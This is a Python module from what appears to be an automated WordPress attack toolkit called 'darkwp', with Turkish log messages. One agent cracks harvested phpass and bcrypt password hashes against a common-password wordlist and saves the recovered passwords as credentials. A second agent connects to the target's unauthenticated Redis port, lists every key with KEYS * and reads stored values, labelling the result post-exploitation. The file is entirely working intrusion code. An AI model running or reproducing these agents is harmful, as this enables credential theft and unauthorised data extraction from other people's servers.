# agents/tier19.py — HashCrack (phpass/bcrypt) + RedisDeep (unauth dump)
import sys, re, socket, hashlib
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

try:
    import bcrypt as _bcrypt
except Exception:
    _bcrypt = None

ITOA64 = "./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
WORDLIST = ("admin","admin123","password","123456","wordpress","letmein","qwerty",
            "root","toor","123456789","welcome","changeme","demo","pass","test",
            "adminadmin","1234","secret","superadmin")


def _encode64(inp, count):
    outp = []; i = 0
    while i < count:
        value = inp[i]; i += 1
        outp.append(ITOA64[value & 0x3f])
        if i < count: value |= inp[i] << 8
        outp.append(ITOA64[(value >> 6) & 0x3f])
        if i >= count: break
        i += 1
        if i < count: value |= inp[i] << 16
        outp.append(ITOA64[(value >> 12) & 0x3f])
        if i >= count: break
        i += 1
        outp.append(ITOA64[(value >> 18) & 0x3f])
    return "".join(outp)


def phpass_check(pw, h):
    if not h or len(h) < 34 or h[:3] not in ("$P$", "$H$"):
        return False
    try:
        count = 1 << ITOA64.index(h[3])
    except Exception:
        return False
    salt = h[4:12]
    hsh = hashlib.md5((salt + pw).encode("utf-8", "ignore")).digest()
    for _ in range(count):
        hsh = hashlib.md5(hsh + pw.encode("utf-8", "ignore")).digest()
    return h[12:] == _encode64(hsh, 16)


class HashCrackAgent(Agent):
    name = "HashCrackAgent"
    def followup(self, bus, http):
        if bus.data.get("_hashcrack_done"): return
        bus.data["_hashcrack_done"] = True
        hs = set()
        for f in bus.findings:
            txt = (f.get("detail") or "") + " " + (f.get("evidence") or "")
            for m in re.finditer(r'\$[PH]\$[./0-9A-Za-z]{31}', txt or ""): hs.add(m.group(0))
            for m in re.finditer(r'\$2[aby]\$\d\d\$[./0-9A-Za-z]{53}', txt or ""): hs.add(m.group(0))
        for c in (bus.data.get("creds") or []):
            for v in (c.get("raw") or {}).values():
                sv = str(v or "")
                if sv.startswith(("$P$", "$H$", "$2a$", "$2y$", "$2b$")): hs.add(sv)
        for w in (bus.data.get("wp_hashes") or []):
            try:
                hh = w.get("hash") if isinstance(w, dict) else None
                if hh: hs.add(str(hh))
            except Exception: pass
        if not hs: return
        cracked = []
        for h in list(hs)[:10]:
            for pw in WORDLIST:
                ok = False
                if h.startswith(("$P$", "$H$")):
                    ok = phpass_check(pw, h)
                elif h.startswith(("$2a$", "$2y$", "$2b$")) and _bcrypt:
                    try: ok = _bcrypt.checkpw(pw.encode(), h.encode())
                    except Exception: ok = False
                if ok:
                    cracked.append((h, pw)); break
        if cracked:
            ev = "; ".join("%s => %s" % (h[:16] + "...", pw) for h, pw in cracked)[:400]
            bus.data.setdefault("creds", []).append({"source": "hashcrack",
                "raw": {"PASSWORD": cracked[0][1]}})
            bus.add_finding("Hash kirildi (parola cozuldu)", "High", getattr(bus, "target", ""),
                detail="%d hash" % len(cracked), evidence=ev,
                exploited=True, confidence="kesin", how="phpass/bcrypt wordlist",
                category="Crypto", verification=["hash_match"])
        bus.log("  [hash] %d hash denendi, %d cozuldu" % (len(hs), len(cracked)))


class RedisDeepAgent(Agent):
    name = "RedisDeepAgent"
    def followup(self, bus, http):
        if bus.data.get("_redis_deep_done"): return
        bus.data["_redis_deep_done"] = True
        host = getattr(bus, "domain", None) or getattr(bus, "host", None)
        if not host: return
        try:
            s = socket.socket(); s.settimeout(3); s.connect((host, 6379))
            s.sendall(b"PING\r\n"); d = s.recv(128)
            if b"+PONG" not in d:
                s.close(); return
            s.sendall(b"INFO\r\n"); info = s.recv(2048)
            s.sendall(b"KEYS *\r\n"); keys = s.recv(4096)
            keylist = []
            for m in re.finditer(rb'\$\d+\r\n([^\r\n]+)\r\n', keys or b""):
                keylist.append(m.group(1).decode("utf-8", "ignore"))
            vals = []
            for k in keylist[:5]:
                try:
                    s.sendall(("GET %s\r\n" % k).encode())
                    v = s.recv(1024)
                    vals.append("%s=%s" % (k, v[:80].decode("utf-8", "ignore").replace("\r", " ").replace("\n", " ")))
                except Exception: pass
            s.close()
            ev = (info or b"")[:200].decode("utf-8", "ignore") + " | keys=" + ",".join(keylist[:8]) + " | " + " ; ".join(vals)
            bus.add_finding("Redis unauth (derin)", "Critical", getattr(bus, "target", ""),
                detail="6379 PING->PONG, KEYS *", evidence=ev.replace("\n", " ")[:400],
                exploited=True, confidence="kesin", how="socket PING/INFO/KEYS",
                category="PostExploit", verification=["redis_pong", "keys_read"])
        except Exception:
            pass
